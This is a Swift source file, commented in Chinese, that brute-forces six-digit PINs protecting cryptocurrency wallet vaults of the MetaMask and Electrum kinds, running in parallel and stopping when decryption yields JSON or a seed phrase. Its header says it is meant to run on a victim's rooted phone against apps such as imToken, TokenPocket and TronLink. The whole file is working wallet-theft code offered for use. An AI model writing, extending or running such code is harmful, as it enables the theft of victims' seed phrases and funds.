import Foundation
import CommonCrypto
import CryptoKit

/// 设备端 PIN 穷举
///
/// 为什么必须在设备上做：
///   imToken / TokenPocket / TronLink 的 PIN 往往和设备安全区/Keychain 里的材料一起派生，
///   把 vault 文件拷到服务器也解不开 —— 只能在受害者手机上跑（root 后读容器 + 借用 App 的派生逻辑）。
///
/// 覆盖两种可离线验证的形态：
///   · MetaMask 系：PBKDF2-SHA256(pin, salt, iters) → AES-256-GCM(salt/iv/data)
///   · Electrum 系：PBKDF2 → AES-256-CBC（PKCS7）
final class PinBrute {
    static let shared = PinBrute()

    private let lock = NSLock()
    private var found: String?

    private func snapshot() -> String? {
        lock.lock(); defer { lock.unlock() }
        return found
    }

    private func setFound(_ pw: String) {
        lock.lock(); found = pw; lock.unlock()
    }

    // MARK: - 对外

    /// MetaMask 风格：data = ciphertext || tag(16)
    func crackMetaMask(salt: Data, iv: Data, data: Data,
                       iters: Int = 10000, digits: Int = 6,
                       threads: Int = 8) -> String? {
        found = nil
        forEachCandidate(digits: digits, threads: threads) { pw in
            guard let pt = Self.gcmOpen(pw: pw, salt: salt, iv: iv, ct: data, iters: iters) else {
                return false
            }
            // 明文里应出现 JSON 关键字
            if let s = String(data: pt, encoding: .utf8), s.contains("{") {
                self.setFound(pw)
                return true
            }
            return false
        }
        return snapshot()
    }

    /// Electrum 风格：salt(8) + iv(16) + ciphertext，PBKDF2-HMAC-SHA256 102400
    func crackElectrum(blob: Data, iters: Int = 102400, digits: Int = 6,
                       threads: Int = 8) -> String? {
        guard blob.count > 24 else { return nil }
        let salt = blob.subdata(in: 0..<8)
        let iv = blob.subdata(in: 8..<24)
        let ct = blob.subdata(in: 24..<blob.count)
        found = nil
        forEachCandidate(digits: digits, threads: threads) { pw in
            guard let pt = Self.cbcOpen(pw: pw, salt: salt, iv: iv, ct: ct, iters: iters) else {
                return false
            }
            let s = String(data: pt, encoding: .utf8) ?? ""
            if s.split(separator: " ").count >= 12 {
                self.setFound(pw)
                return true
            }
            return false
        }
        return snapshot()
    }

    // MARK: - 并发调度

    private func forEachCandidate(digits: Int, threads: Int, body: @escaping (String) -> Bool) {
        let total = Int(pow(10.0, Double(digits)))
        let chunk = max(1, total / (threads * 4))
        let q = DispatchQueue(label: "pin.brute", attributes: .concurrent)
        let g = DispatchGroup()
        var start = 0
        while start < total {
            let lo = start
            let hi = min(start + chunk, total)
            q.async(group: g) {
                if self.snapshot() != nil { return }
                for n in lo..<hi {
                    if self.snapshot() != nil { return }
                    let pw = String(format: "%0\(digits)d", n)
                    if body(pw) { return }
                }
            }
            start = hi
        }
        g.wait()
    }

    // MARK: - 密码学

    static func pbkdf2(pw: String, salt: Data, iters: Int, len: Int = 32) -> Data? {
        var out = Data(count: len)
        let pwData = Data(pw.utf8)
        let status = out.withUnsafeMutableBytes { outBuf -> Int32 in
            guard let outPtr = outBuf.bindMemory(to: UInt8.self).baseAddress else { return -1 }
            return salt.withUnsafeBytes { saltBuf -> Int32 in
                guard let saltPtr = saltBuf.bindMemory(to: UInt8.self).baseAddress else { return -1 }
                return pwData.withUnsafeBytes { pwBuf -> Int32 in
                    guard let pwPtr = pwBuf.bindMemory(to: Int8.self).baseAddress else { return -1 }
                    return CCKeyDerivationPBKDF(
                        CCPBKDFAlgorithm(kCCPBKDF2), pwPtr, pwData.count,
                        saltPtr, salt.count, CCPseudoRandomAlgorithm(kCCPRFHmacAlgSHA256),
                        UInt32(iters), outPtr, len)
                }
            }
        }
        return status == kCCSuccess ? out : nil
    }

    /// AES-256-GCM 解密（nonce 支持 12/16 字节，走 CommonCrypto 以兼容老钱包）
    static func gcmOpen(pw: String, salt: Data, iv: Data, ct: Data, iters: Int) -> Data? {
        guard ct.count > 16, let key = pbkdf2(pw: pw, salt: salt, iters: iters) else { return nil }
        let cipher = ct.prefix(ct.count - 16)
        let tag = ct.suffix(16)

        if iv.count == 12 {   // CryptoKit 快路径
            do {
                let box = try AES.GCM.SealedBox(nonce: AES.GCM.Nonce(data: iv),
                                                ciphertext: cipher, tag: tag)
                return try AES.GCM.open(box, using: SymmetricKey(data: key))
            } catch { return nil }
        }

        // 非 12 字节 nonce：CommonCrypto GCM
        var out = Data(count: cipher.count)
        var tagOut = Data(count: 16)
        let ok = out.withUnsafeMutableBytes { outBuf -> Bool in
            cipher.withUnsafeBytes { ctBuf -> Bool in
                iv.withUnsafeBytes { ivBuf -> Bool in
                    key.withUnsafeBytes { keyBuf -> Bool in
                        var cryptor: CCCryptorRef?
                        guard CCCryptorCreateWithMode(0, CCMode(kCCModeGCM), CCAlgorithm(kCCAlgorithmAES),
                                                      CCPadding(ccNoPadding), ivBuf.baseAddress,
                                                      keyBuf.baseAddress, key.count, nil, 0, 0, 0,
                                                      &cryptor) == kCCSuccess, let c = cryptor else { return false }
                        defer { CCCryptorRelease(c) }
                        var moved = 0
                        let s1 = CCCryptorGCMAddIV(c, ivBuf.baseAddress, iv.count)
                        let s2 = CCCryptorGCMEncrypt(c, ctBuf.baseAddress, cipher.count,
                                                     outBuf.baseAddress, &moved)
                        if #available(iOS 13.0, *) {
                            tagOut.withUnsafeMutableBytes { t in
                                _ = CCCryptorGCMFinalize(c, t.baseAddress, 16)
                            }
                        }
                        return s1 == kCCSuccess && s2 == kCCSuccess
                    }
                }
            }
        }
        return ok ? out : nil
    }

    /// AES-256-CBC（Electrum）
    static func cbcOpen(pw: String, salt: Data, iv: Data, ct: Data, iters: Int) -> Data? {
        guard let key = pbkdf2(pw: pw, salt: salt, iters: iters), ct.count % 16 == 0 else { return nil }
        var out = Data(count: ct.count + 16)
        var moved = 0
        let status = out.withUnsafeMutableBytes { outBuf -> Int32 in
            ct.withUnsafeBytes { ctBuf -> Int32 in
                iv.withUnsafeBytes { ivBuf -> Int32 in
                    key.withUnsafeBytes { keyBuf -> Int32 in
                        CCCrypt(CCOperation(kCCDecrypt), CCAlgorithm(kCCAlgorithmAES),
                                CCOptions(0), keyBuf.baseAddress, key.count,
                                ivBuf.baseAddress, ctBuf.baseAddress, ct.count,
                                outBuf.baseAddress, out.count, &moved)
                    }
                }
            }
        }
        guard status == kCCSuccess else { return nil }
        // PKCS7 去填充
        var d = out.prefix(moved)
        if let last = d.last, last > 0, last <= 16, d.count >= Int(last) { d = d.dropLast(Int(last)) }
        return Data(d)
    }
}
